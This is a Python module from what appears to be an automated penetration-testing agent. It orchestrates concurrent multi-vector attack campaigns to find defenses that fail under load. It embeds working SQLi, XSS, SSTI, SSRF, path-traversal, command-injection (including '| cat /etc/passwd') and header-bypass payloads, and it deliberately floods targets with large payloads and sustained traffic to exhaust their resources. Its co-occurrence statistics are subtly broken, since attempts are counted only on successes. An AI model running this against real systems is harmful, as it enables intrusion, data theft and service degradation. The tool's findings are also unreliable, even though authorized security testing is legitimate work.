"""
Cognitive Overload Orchestrator — Concurrent multi-vector attack correlation.

Humans can't do this. A human pentester runs one tool at a time and watches
the output. This module launches N concurrent attack streams across different
vectors and endpoints simultaneously, then correlates results at microsecond
granularity to find defense degradation patterns.

Why this works:
  - WAFs, rate limiters, and application firewalls have finite processing budgets.
    When saturated by SQLi probes on /api/search, the XSS filter on /api/comments
    may degrade or fall behind.
  - Thread-pool exhaustion in the application can cause race conditions where
    input validation is skipped under load.
  - Connection-pool saturation can force fallback code paths that lack the
    same security controls as the primary path.
  - Garbage collection pauses under load can create timing windows where
    checks are skipped.

Key capability: co-occurrence analysis.
  "XSS succeeds 3x more when SQLi is running simultaneously"
  "Auth bypass only works during the 200ms GC pause induced by large payload upload"

Integration:
  - agi_loop.py _adapt(): every 50 iterations on mature runs, launch a 60-second campaign
  - waf_fingerprinter.py: defense profiling data feeds stream configuration
  - technique_graph.py: co-occurrence edges recorded for cross-run learning

Feature flag: VEXT_COGNITIVE_OVERLOAD_ENABLED (default false)
"""
from __future__ import annotations

import asyncio
import logging
import os
import time
from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional, Set, Tuple
from uuid import uuid4

import httpx

logger = logging.getLogger(__name__)

COGNITIVE_OVERLOAD_ENABLED = os.getenv(
    "VEXT_COGNITIVE_OVERLOAD_ENABLED", "false"
).lower() in ("true", "1", "yes")

_HTTP_TIMEOUT_S = 10.0
_DEFAULT_CAMPAIGN_DURATION_S = 60
_MAX_CONCURRENT_STREAMS = 20
_STREAM_SEMAPHORE_LIMIT = 5     # max concurrent requests per stream
_ISOLATION_RETRIES = 3          # retries for isolating overload-dependent vulns
_MIN_CO_OCCURRENCE_RATIO = 2.0  # minimum ratio for correlation significance


# ---------------------------------------------------------------------------
# Attack vector templates — used to construct concurrent streams
# ---------------------------------------------------------------------------

_VECTOR_TEMPLATES: Dict[str, List[Dict[str, Any]]] = {
    "sqli": [
        {"payload": "' OR 1=1--", "content_type": "application/x-www-form-urlencoded"},
        {"payload": "1' UNION SELECT NULL--", "content_type": "application/x-www-form-urlencoded"},
        {"payload": "1; WAITFOR DELAY '0:0:1'--", "content_type": "application/x-www-form-urlencoded"},
        {"payload": "' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))--", "content_type": "application/x-www-form-urlencoded"},
    ],
    "xss": [
        {"payload": "<script>alert(1)</script>", "content_type": "text/html"},
        {"payload": '"><img src=x onerror=alert(1)>', "content_type": "text/html"},
        {"payload": "javascript:alert(1)", "content_type": "text/html"},
        {"payload": "<svg onload=alert(1)>", "content_type": "text/html"},
    ],
    "ssti": [
        {"payload": "{{7*7}}", "content_type": "text/plain"},
        {"payload": "${7*7}", "content_type": "text/plain"},
        {"payload": "#{7*7}", "content_type": "text/plain"},
        {"payload": "<%= 7*7 %>", "content_type": "text/plain"},
    ],
    "ssrf": [
        {"payload": "http://169.254.169.254/latest/meta-data/", "content_type": "text/plain"},
        {"payload": "http://127.0.0.1:80/", "content_type": "text/plain"},
        {"payload": "http://[::1]/", "content_type": "text/plain"},
    ],
    "path_traversal": [
        {"payload": "../../etc/passwd", "content_type": "text/plain"},
        {"payload": "..\\..\\windows\\system32\\config\\sam", "content_type": "text/plain"},
        {"payload": "....//....//etc/passwd", "content_type": "text/plain"},
    ],
    "command_injection": [
        {"payload": "; id", "content_type": "text/plain"},
        {"payload": "| cat /etc/passwd", "content_type": "text/plain"},
        {"payload": "`id`", "content_type": "text/plain"},
        {"payload": "$(id)", "content_type": "text/plain"},
    ],
    "header_injection": [
        {"payload": "X-Forwarded-For: 127.0.0.1", "inject_as": "header"},
        {"payload": "X-Original-URL: /admin", "inject_as": "header"},
        {"payload": "X-Rewrite-URL: /admin", "inject_as": "header"},
    ],
    "large_payload": [
        {"payload": "A" * 100000, "content_type": "text/plain", "purpose": "memory_pressure"},
        {"payload": "B" * 500000, "content_type": "text/plain", "purpose": "gc_trigger"},
    ],
}


# ---------------------------------------------------------------------------
# Data structures
# ---------------------------------------------------------------------------

@dataclass
class StreamResult:
    """Result of a single request within an attack stream."""
    stream_id: str = ""
    vector: str = ""
    endpoint: str = ""
    payload_index: int = 0
    timestamp_us: int = 0        # microsecond precision
    status_code: int = 0
    response_time_ms: float = 0.0
    response_length: int = 0
    success: bool = False        # True if the payload appeared to work
    evidence: str = ""
    error: str = ""

    @property
    def timestamp_s(self) -> float:
        return self.timestamp_us / 1_000_000


@dataclass
class AttackStream:
    """A single concurrent attack stream targeting one endpoint with one vector."""
    stream_id: str = ""
    vector: str = ""
    endpoint: str = ""
    payloads: List[Dict[str, Any]] = field(default_factory=list)
    results: List[StreamResult] = field(default_factory=list)
    started_at: float = 0.0
    finished_at: float = 0.0

    def __post_init__(self):
        if not self.stream_id:
            self.stream_id = f"stream-{uuid4().hex[:10]}"

    @property
    def success_count(self) -> int:
        return sum(1 for r in self.results if r.success)

    @property
    def total_requests(self) -> int:
        return len(self.results)

    @property
    def avg_response_ms(self) -> float:
        times = [r.response_time_ms for r in self.results if r.response_time_ms > 0]
        return sum(times) / len(times) if times else 0.0


@dataclass
class CoOccurrence:
    """A co-occurrence relationship between two attack vectors."""
    vector_a: str = ""
    vector_b: str = ""
    endpoint_a: str = ""
    endpoint_b: str = ""
    # Successes when both active vs when only vector_a is active
    successes_concurrent: int = 0
    successes_isolated: int = 0
    attempts_concurrent: int = 0
    attempts_isolated: int = 0
    ratio: float = 0.0          # concurrent_rate / isolated_rate
    significant: bool = False    # True if ratio >= _MIN_CO_OCCURRENCE_RATIO
    confirmed: bool = False      # True after isolation test confirms dependency

    @property
    def concurrent_rate(self) -> float:
        return self.successes_concurrent / self.attempts_concurrent if self.attempts_concurrent else 0.0

    @property
    def isolated_rate(self) -> float:
        return self.successes_isolated / self.attempts_isolated if self.attempts_isolated else 0.0


@dataclass
class OverloadCampaign:
    """A complete overload campaign with all streams and analysis."""
    campaign_id: str = ""
    target_url: str = ""
    streams: List[AttackStream] = field(default_factory=list)
    co_occurrences: List[CoOccurrence] = field(default_factory=list)
    defense_failures: List[Dict[str, Any]] = field(default_factory=list)
    started_at: float = 0.0
    finished_at: float = 0.0
    duration_s: float = 0.0

    def __post_init__(self):
        if not self.campaign_id:
            self.campaign_id = f"overload-{uuid4().hex[:12]}"


# ---------------------------------------------------------------------------
# Success detection heuristics
# ---------------------------------------------------------------------------

def _detect_success(
    vector: str,
    payload: str,
    status_code: int,
    body: str,
    response_time_ms: float,
) -> Tuple[bool, str]:
    """
    Detect if a payload succeeded based on response characteristics.
    Returns (success, evidence_snippet).
    """
    evidence = ""

    if vector == "sqli":
        # SQL error messages or timing-based detection
        sql_errors = [
            "sql syntax", "mysql", "postgresql", "sqlite", "oracle",
            "unclosed quotation", "syntax error", "quoted string not properly",
            "you have an error in your sql",
        ]
        body_lower = body.lower()
        for err in sql_errors:
            if err in body_lower:
                idx = body_lower.find(err)
                evidence = body[max(0, idx - 50):idx + len(err) + 50]
                return True, evidence
        # Time-based: if WAITFOR payload and response > 900ms
        if "waitfor" in payload.lower() and response_time_ms > 900:
            return True, f"Time-based: {response_time_ms:.0f}ms response"

    elif vector == "xss":
        # Payload reflected without encoding
        if payload in body:
            idx = body.find(payload)
            evidence = body[max(0, idx - 30):idx + len(payload) + 30]
            return True, evidence

    elif vector == "ssti":
        # Math evaluation
        if "49" in body and ("{{7*7}}" in payload or "${7*7}" in payload):
            return True, "SSTI math eval: 49 in response"
        if "49" in body and ("#{7*7}" in payload or "<%= 7*7 %>" in payload):
            return True, "SSTI math eval: 49 in response"

    elif vector == "ssrf":
        # IMDS response markers
        if "ami-id" in body.lower() or "instance-id" in body.lower():
            return True, "SSRF: IMDS metadata in response"
        if status_code == 200 and "127.0.0.1" in payload and len(body) > 100:
            return True, "SSRF: internal endpoint accessible"

    elif vector == "path_traversal":
        if "root:" in body or "daemon:" in body:
            return True, "Path traversal: /etc/passwd content"
        if "[boot loader]" in body.lower():
            return True, "Path traversal: Windows system file"

    elif vector == "command_injection":
        if "uid=" in body and "gid=" in body:
            return True, "Command injection: id output"
        if "root:" in body:
            return True, "Command injection: passwd content"

    elif vector == "header_injection":
        # Admin page content when injecting override headers
        if status_code == 200 and ("admin" in body.lower()[:500]):
            return True, "Header injection: admin panel accessible"

    return False, ""


# ---------------------------------------------------------------------------
# Main class
# ---------------------------------------------------------------------------

class CognitiveOverloadOrchestrator:
    """
    Launch N concurrent attack streams, each targeting a different endpoint
    with a different vector. Correlate results at microsecond precision to
    find defense degradation patterns.

    This is impossible for humans because:
    1. Humans can't run 20 concurrent attack streams while tracking each result
    2. Humans can't correlate success timing across streams at microsecond resolution
    3. Humans can't systematically isolate whether success was load-dependent
    4. Humans can't build a statistical co-occurrence matrix across attack types

    Integration:
    - agi_loop.py _adapt(): every 50 iterations on mature runs
    - technique_graph.py: co-occurrence edges for cross-run learning
    - waf_fingerprinter.py: defense profiling feeds stream config
    """

    def __init__(
        self,
        run_id: str,
        agent_id: str,
        redis_client: Any = None,
        http_client: Optional[httpx.AsyncClient] = None,
    ):
        self._run_id = run_id
        self._agent_id = agent_id
        self._redis = redis_client
        self._http = http_client
        self._campaigns: List[OverloadCampaign] = []

    # ── 1. Launch Overload Campaign ─────────────────────────────────────

    async def launch_overload_campaign(
        self,
        target_url: str,
        endpoints: List[str],
        attack_vectors: Optional[List[str]] = None,
        duration_s: int = _DEFAULT_CAMPAIGN_DURATION_S,
    ) -> OverloadCampaign:
        """
        Launch N concurrent attack streams, one per (vector, endpoint) pair.

        Each stream uses its own semaphore to control request rate while all
        streams run in parallel via asyncio.gather.

        Args:
            target_url: Base target URL
            endpoints: List of endpoint URLs to target
            attack_vectors: List of vector names (keys from _VECTOR_TEMPLATES).
                           If None, uses all available vectors.
            duration_s: Campaign duration in seconds (default 60)

        Returns:
            OverloadCampaign with all stream results and correlations
        """
        if not COGNITIVE_OVERLOAD_ENABLED:
            return OverloadCampaign(target_url=target_url)

        if not self._http:
            self._http = httpx.AsyncClient(
                timeout=_HTTP_TIMEOUT_S,
                verify=False,
                follow_redirects=True,
            )

        vectors = attack_vectors or list(_VECTOR_TEMPLATES.keys())
        campaign = OverloadCampaign(
            target_url=target_url,
            started_at=time.time(),
        )

        # Build streams: one per (vector, endpoint) pair, capped at MAX
        streams: List[AttackStream] = []
        for vector in vectors:
            templates = _VECTOR_TEMPLATES.get(vector, [])
            if not templates:
                continue
            for endpoint in endpoints:
                if len(streams) >= _MAX_CONCURRENT_STREAMS:
                    break
                stream = AttackStream(
                    vector=vector,
                    endpoint=endpoint,
                    payloads=list(templates),
                )
                streams.append(stream)
            if len(streams) >= _MAX_CONCURRENT_STREAMS:
                break

        campaign.streams = streams

        logger.info(
            "CognitiveOverload: launching campaign %s with %d streams "
            "(%d vectors x %d endpoints) for %ds",
            campaign.campaign_id, len(streams), len(vectors),
            len(endpoints), duration_s,
        )

        # Launch all streams concurrently
        deadline = time.time() + duration_s
        tasks = [
            self.run_attack_stream(stream, deadline)
            for stream in streams
        ]
        await asyncio.gather(*tasks, return_exceptions=True)

        campaign.finished_at = time.time()
        campaign.duration_s = campaign.finished_at - campaign.started_at

        # Correlate results
        campaign.co_occurrences = self.correlate_cross_stream_results(campaign)

        # Isolate overload-dependent vulns
        confirmed = await self.isolate_overload_dependent_vulns(
            campaign.co_occurrences, target_url, endpoints,
        )
        for co in campaign.co_occurrences:
            if any(
                c.vector_a == co.vector_a and c.vector_b == co.vector_b
                for c in confirmed
            ):
                co.confirmed = True

        # Generate defense failure map
        campaign.defense_failures = self.generate_defense_failure_map(campaign)

        self._campaigns.append(campaign)

        # Persist to Redis
        self._persist_campaign(campaign)

        total_requests = sum(s.total_requests for s in streams)
        total_successes = sum(s.success_count for s in streams)
        significant_correlations = sum(
            1 for co in campaign.co_occurrences if co.significant
        )

        logger.info(
            "CognitiveOverload: campaign %s complete — %d requests, %d successes, "
            "%d significant correlations, %d confirmed overload-dependent",
            campaign.campaign_id, total_requests, total_successes,
            significant_correlations,
            sum(1 for co in campaign.co_occurrences if co.confirmed),
        )

        return campaign

    # ── 2. Run Attack Stream ────────────────────────────────────────────

    async def run_attack_stream(
        self,
        stream: AttackStream,
        deadline: float,
    ) -> AttackStream:
        """
        Execute a single attack vector against an endpoint, recording all
        responses with microsecond timestamps.

        Uses a semaphore to limit concurrent requests per stream while
        allowing multiple streams to run in parallel.
        """
        sem = asyncio.Semaphore(_STREAM_SEMAPHORE_LIMIT)
        stream.started_at = time.time()
        payload_idx = 0

        while time.time() < deadline:
            payload = stream.payloads[payload_idx % len(stream.payloads)]
            payload_idx += 1

            async with sem:
                result = await self._execute_single_probe(
                    stream_id=stream.stream_id,
                    vector=stream.vector,
                    endpoint=stream.endpoint,
                    payload=payload,
                    payload_index=payload_idx,
                )
                stream.results.append(result)

            # Brief jitter to avoid perfect synchronization
            await asyncio.sleep(0.05 + (hash(stream.stream_id) % 50) / 1000)

        stream.finished_at = time.time()
        return stream

    async def _execute_single_probe(
        self,
        stream_id: str,
        vector: str,
        endpoint: str,
        payload: Dict[str, Any],
        payload_index: int,
    ) -> StreamResult:
        """Execute a single probe request and measure response."""
        result = StreamResult(
            stream_id=stream_id,
            vector=vector,
            endpoint=endpoint,
            payload_index=payload_index,
            timestamp_us=int(time.time() * 1_000_000),
        )

        payload_text = payload.get("payload", "")
        inject_as = payload.get("inject_as", "body")

        try:
            start = time.monotonic()

            if inject_as == "header":
                # Inject as HTTP header
                header_name, header_value = payload_text.split(": ", 1)
                resp = await self._http.get(
                    endpoint,
                    headers={header_name: header_value},
                    timeout=_HTTP_TIMEOUT_S,
                )
            else:
                # Inject as POST body parameter
                resp = await self._http.post(
                    endpoint,
                    data={"input": payload_text, "q": payload_text},
                    timeout=_HTTP_TIMEOUT_S,
                )

            elapsed_ms = (time.monotonic() - start) * 1000
            result.status_code = resp.status_code
            result.response_time_ms = elapsed_ms
            result.response_length = len(resp.content)

            body = resp.text[:10000]
            success, evidence = _detect_success(
                vector, payload_text, resp.status_code, body, elapsed_ms,
            )
            result.success = success
            result.evidence = evidence

        except httpx.TimeoutException:
            result.error = "timeout"
            result.response_time_ms = _HTTP_TIMEOUT_S * 1000
        except Exception as exc:
            result.error = str(exc)[:200]

        return result

    # ── 3. Correlate Cross-Stream Results ───────────────────────────────

    def correlate_cross_stream_results(
        self,
        campaign: OverloadCampaign,
    ) -> List[CoOccurrence]:
        """
        For each success in any stream, check if other streams were active at
        that timestamp. Build a co-occurrence matrix.

        "XSS succeeds 3x more when SQLi is running simultaneously."

        Uses a 500ms window for co-occurrence detection — if stream B had a
        request within 500ms of stream A's success, they are "concurrent."
        """
        co_occurrence_window_us = 500_000  # 500ms in microseconds
        co_map: Dict[Tuple[str, str], CoOccurrence] = {}

        # Index all results by stream for fast lookup
        stream_results: Dict[str, List[StreamResult]] = {}
        for stream in campaign.streams:
            stream_results[stream.stream_id] = sorted(
                stream.results, key=lambda r: r.timestamp_us
            )

        for stream_a in campaign.streams:
            successes_a = [r for r in stream_a.results if r.success]
            if not successes_a:
                continue

            for stream_b in campaign.streams:
                if stream_b.stream_id == stream_a.stream_id:
                    continue

                key = (stream_a.vector, stream_b.vector)
                if key not in co_map:
                    co_map[key] = CoOccurrence(
                        vector_a=stream_a.vector,
                        vector_b=stream_b.vector,
                        endpoint_a=stream_a.endpoint,
                        endpoint_b=stream_b.endpoint,
                    )

                co = co_map[key]

                for success in successes_a:
                    # Check if stream_b was active (had results) near this timestamp
                    b_results = stream_results.get(stream_b.stream_id, [])
                    concurrent = any(
                        abs(br.timestamp_us - success.timestamp_us) <= co_occurrence_window_us
                        for br in b_results
                    )

                    co.attempts_concurrent += 1 if concurrent else 0
                    co.attempts_isolated += 1 if not concurrent else 0

                    if concurrent:
                        co.successes_concurrent += 1
                    else:
                        co.successes_isolated += 1

        # Compute ratios and significance
        result: List[CoOccurrence] = []
        for co in co_map.values():
            if co.attempts_concurrent > 0 and co.attempts_isolated > 0:
                concurrent_rate = co.successes_concurrent / co.attempts_concurrent
                isolated_rate = co.successes_isolated / co.attempts_isolated
                if isolated_rate > 0:
                    co.ratio = concurrent_rate / isolated_rate
                elif concurrent_rate > 0:
                    co.ratio = float("inf")
                co.significant = co.ratio >= _MIN_CO_OCCURRENCE_RATIO
            result.append(co)

        significant = [co for co in result if co.significant]
        if significant:
            logger.info(
                "CognitiveOverload: %d significant co-occurrences found",
                len(significant),
            )
            for co in significant:
                logger.info(
                    "  %s succeeds %.1fx more when %s is concurrent "
                    "(%.2f vs %.2f success rate)",
                    co.vector_a, co.ratio, co.vector_b,
                    co.concurrent_rate, co.isolated_rate,
                )

        return result

    # ── 4. Isolate Overload-Dependent Vulns ─────────────────────────────

    async def isolate_overload_dependent_vulns(
        self,
        correlations: List[CoOccurrence],
        target_url: str,
        endpoints: List[str],
    ) -> List[CoOccurrence]:
        """
        For correlated pairs, run the successful attack WITH and WITHOUT
        concurrent load to confirm the dependency.

        This is the scientific confirmation step: run the XSS payload alone
        (fails), then run it while SQLi is hammering another endpoint (succeeds).
        Repeat N times to build statistical confidence.
        """
        if not COGNITIVE_OVERLOAD_ENABLED:
            return []

        if not self._http:
            self._http = httpx.AsyncClient(
                timeout=_HTTP_TIMEOUT_S,
                verify=False,
                follow_redirects=True,
            )

        confirmed: List[CoOccurrence] = []
        significant = [co for co in correlations if co.significant]

        for co in significant:
            templates_a = _VECTOR_TEMPLATES.get(co.vector_a, [])
            templates_b = _VECTOR_TEMPLATES.get(co.vector_b, [])
            if not templates_a or not templates_b:
                continue

            isolated_successes = 0
            concurrent_successes = 0

            for trial in range(_ISOLATION_RETRIES):
                # Trial A: run vector_a ALONE (no concurrent load)
                result_alone = await self._execute_single_probe(
                    stream_id=f"isolation-{co.vector_a}-alone-{trial}",
                    vector=co.vector_a,
                    endpoint=co.endpoint_a,
                    payload=templates_a[trial % len(templates_a)],
                    payload_index=trial,
                )
                if result_alone.success:
                    isolated_successes += 1

                # Brief pause
                await asyncio.sleep(1.0)

                # Trial B: run vector_a WITH vector_b concurrent load
                load_task = self._generate_concurrent_load(
                    vector=co.vector_b,
                    endpoint=co.endpoint_b,
                    duration_s=3,
                    templates=templates_b,
                )

                # Start load, wait 500ms for it to build, then probe
                load_future = asyncio.ensure_future(load_task)
                await asyncio.sleep(0.5)

                result_concurrent = await self._execute_single_probe(
                    stream_id=f"isolation-{co.vector_a}-loaded-{trial}",
                    vector=co.vector_a,
                    endpoint=co.endpoint_a,
                    payload=templates_a[trial % len(templates_a)],
                    payload_index=trial,
                )
                if result_concurrent.success:
                    concurrent_successes += 1

                # Wait for load to finish
                try:
                    await asyncio.wait_for(load_future, timeout=5.0)
                except asyncio.TimeoutError:
                    load_future.cancel()

                await asyncio.sleep(0.5)

            # Confirm if concurrent success rate is significantly higher
            if concurrent_successes > isolated_successes:
                co.confirmed = True
                confirmed.append(co)
                logger.info(
                    "OVERLOAD DEPENDENCY CONFIRMED: %s succeeds %d/%d with "
                    "%s load vs %d/%d without",
                    co.vector_a, concurrent_successes, _ISOLATION_RETRIES,
                    co.vector_b, isolated_successes, _ISOLATION_RETRIES,
                )

        return confirmed

    async def _generate_concurrent_load(
        self,
        vector: str,
        endpoint: str,
        duration_s: int,
        templates: List[Dict[str, Any]],
    ) -> None:
        """Generate continuous load on an endpoint for a specified duration."""
        deadline = time.time() + duration_s
        idx = 0
        while time.time() < deadline:
            payload = templates[idx % len(templates)]
            payload_text = payload.get("payload", "")
            try:
                await self._http.post(
                    endpoint,
                    data={"input": payload_text},
                    timeout=_HTTP_TIMEOUT_S,
                )
            except Exception:
                pass
            idx += 1
            await asyncio.sleep(0.02)  # ~50 rps

    # ── 5. Generate Defense Failure Map ─────────────────────────────────

    def generate_defense_failure_map(
        self,
        campaign: OverloadCampaign,
    ) -> List[Dict[str, Any]]:
        """
        Identify which defenses degrade under concurrent multi-vector load.

        Analyzes response patterns to identify:
        - WAF bypass windows (success clusters during high load)
        - Rate limiter exhaustion (429s stop appearing under cross-endpoint load)
        - Input validation failures (payloads reflected only during overload)
        - Timing anomalies (response times spike, indicating resource exhaustion)

        Returns a list of defense failure descriptions for the finding report.
        """
        failures: List[Dict[str, Any]] = []

        for stream in campaign.streams:
            if not stream.results:
                continue

            # Analyze response time distribution
            times = [r.response_time_ms for r in stream.results if r.response_time_ms > 0]
            if not times:
                continue

            avg_time = sum(times) / len(times)
            max_time = max(times)

            # Detect response time spikes (>3x average = resource exhaustion)
            spikes = [r for r in stream.results if r.response_time_ms > avg_time * 3]
            if len(spikes) > 3:
                # Check if successes cluster near spikes
                spike_successes = [r for r in spikes if r.success]
                if spike_successes:
                    failures.append({
                        "type": "resource_exhaustion_bypass",
                        "vector": stream.vector,
                        "endpoint": stream.endpoint,
                        "description": (
                            f"Defense degradation detected: {stream.vector} payloads "
                            f"succeed during response time spikes ({max_time:.0f}ms peak, "
                            f"{avg_time:.0f}ms avg). {len(spike_successes)} successes "
                            f"during {len(spikes)} spike events."
                        ),
                        "spike_count": len(spikes),
                        "spike_successes": len(spike_successes),
                        "avg_response_ms": avg_time,
                        "peak_response_ms": max_time,
                    })

            # Detect rate limiter exhaustion
            status_429_count = sum(
                1 for r in stream.results if r.status_code == 429
            )
            total = len(stream.results)
            if total > 20:
                # If 429s stop appearing in the latter half, rate limiter may be exhausted
                midpoint = total // 2
                first_half_429 = sum(
                    1 for r in stream.results[:midpoint] if r.status_code == 429
                )
                second_half_429 = sum(
                    1 for r in stream.results[midpoint:] if r.status_code == 429
                )
                if first_half_429 > 3 and second_half_429 == 0:
                    failures.append({
                        "type": "rate_limiter_exhaustion",
                        "vector": stream.vector,
                        "endpoint": stream.endpoint,
                        "description": (
                            f"Rate limiter appears exhausted: {first_half_429} 429s in "
                            f"first half, 0 in second half. Concurrent multi-vector "
                            f"load may have overwhelmed the rate limiting backend."
                        ),
                        "first_half_429s": first_half_429,
                        "second_half_429s": second_half_429,
                    })

            # Detect success clustering (successes appear in bursts = defense windows)
            success_timestamps = [
                r.timestamp_us for r in stream.results if r.success
            ]
            if len(success_timestamps) >= 3:
                # Check for temporal clustering
                gaps = [
                    success_timestamps[i + 1] - success_timestamps[i]
                    for i in range(len(success_timestamps) - 1)
                ]
                if gaps:
                    avg_gap = sum(gaps) / len(gaps)
                    tight_clusters = sum(1 for g in gaps if g < avg_gap * 0.3)
                    if tight_clusters >= 2:
                        failures.append({
                            "type": "defense_window",
                            "vector": stream.vector,
                            "endpoint": stream.endpoint,
                            "description": (
                                f"Defense window detected: {stream.vector} successes "
                                f"cluster in time ({tight_clusters} clusters), suggesting "
                                f"periodic defense gaps under concurrent load."
                            ),
                            "cluster_count": tight_clusters,
                            "total_successes": len(success_timestamps),
                        })

        # Analyze co-occurrences for defense failure patterns
        for co in campaign.co_occurrences:
            if co.significant and co.ratio >= 3.0:
                failures.append({
                    "type": "cross_vector_degradation",
                    "vector_primary": co.vector_a,
                    "vector_trigger": co.vector_b,
                    "endpoint_primary": co.endpoint_a,
                    "endpoint_trigger": co.endpoint_b,
                    "description": (
                        f"Cross-vector defense degradation: {co.vector_a} succeeds "
                        f"{co.ratio:.1f}x more frequently when {co.vector_b} is "
                        f"concurrently active. Suggests shared defense resource "
                        f"(WAF, rate limiter, or validation pipeline)."
                    ),
                    "ratio": co.ratio,
                    "confirmed": co.confirmed,
                })

        if failures:
            logger.info(
                "CognitiveOverload: defense failure map — %d failure patterns identified",
                len(failures),
            )

        return failures

    # ── Finding builder ─────────────────────────────────────────────────

    def build_findings(self, campaign: OverloadCampaign) -> List[Dict[str, Any]]:
        """Build finding dicts from campaign results for submission."""
        findings: List[Dict[str, Any]] = []

        # Finding for each confirmed overload-dependent vulnerability
        for co in campaign.co_occurrences:
            if not co.confirmed:
                continue
            findings.append({
                "title": (
                    f"Overload-dependent {co.vector_a} at {co.endpoint_a} "
                    f"(triggered by concurrent {co.vector_b})"
                ),
                "vulnerability_type": co.vector_a,
                "severity": "HIGH",
                "description": (
                    f"A {co.vector_a} vulnerability at {co.endpoint_a} is only "
                    f"exploitable when {co.vector_b} traffic is concurrently targeting "
                    f"{co.endpoint_b}. Success rate: {co.concurrent_rate:.1%} concurrent "
                    f"vs {co.isolated_rate:.1%} isolated ({co.ratio:.1f}x increase).\n\n"
                    f"This suggests the application's defense mechanism (WAF, input "
                    f"validation, or rate limiter) degrades under multi-vector load."
                ),
                "affected_target": co.endpoint_a,
                "category": f"overload_{co.vector_a}",
                "agent_id": self._agent_id,
                "params": {
                    "campaign_id": campaign.campaign_id,
                    "primary_vector": co.vector_a,
                    "trigger_vector": co.vector_b,
                    "concurrent_rate": co.concurrent_rate,
                    "isolated_rate": co.isolated_rate,
                    "ratio": co.ratio,
                },
            })

        # Findings for defense failure patterns
        for failure in campaign.defense_failures:
            if failure["type"] == "resource_exhaustion_bypass":
                findings.append({
                    "title": (
                        f"Resource exhaustion enables {failure['vector']} "
                        f"bypass at {failure['endpoint']}"
                    ),
                    "vulnerability_type": failure["vector"],
                    "severity": "MEDIUM",
                    "description": failure["description"],
                    "affected_target": failure["endpoint"],
                    "category": "defense_degradation",
                    "agent_id": self._agent_id,
                    "params": failure,
                })

        return findings

    # ── Redis persistence ───────────────────────────────────────────────

    def _persist_campaign(self, campaign: OverloadCampaign) -> None:
        if not self._redis:
            return
        try:
            import json
            summary = {
                "campaign_id": campaign.campaign_id,
                "target_url": campaign.target_url,
                "stream_count": len(campaign.streams),
                "total_requests": sum(s.total_requests for s in campaign.streams),
                "total_successes": sum(s.success_count for s in campaign.streams),
                "significant_correlations": sum(
                    1 for co in campaign.co_occurrences if co.significant
                ),
                "confirmed_dependencies": sum(
                    1 for co in campaign.co_occurrences if co.confirmed
                ),
                "defense_failures": len(campaign.defense_failures),
                "duration_s": campaign.duration_s,
                "started_at": str(campaign.started_at),
            }
            self._redis.xadd(
                f"overload_campaigns:{self._run_id}",
                {"data": json.dumps(summary)},
                maxlen=100,
            )
        except Exception as exc:
            logger.debug("Redis campaign persist failed: %s", exc)

    # ── Query methods ───────────────────────────────────────────────────

    def get_stats(self) -> Dict[str, Any]:
        return {
            "total_campaigns": len(self._campaigns),
            "total_requests": sum(
                sum(s.total_requests for s in c.streams)
                for c in self._campaigns
            ),
            "total_successes": sum(
                sum(s.success_count for s in c.streams)
                for c in self._campaigns
            ),
            "confirmed_dependencies": sum(
                sum(1 for co in c.co_occurrences if co.confirmed)
                for c in self._campaigns
            ),
        }
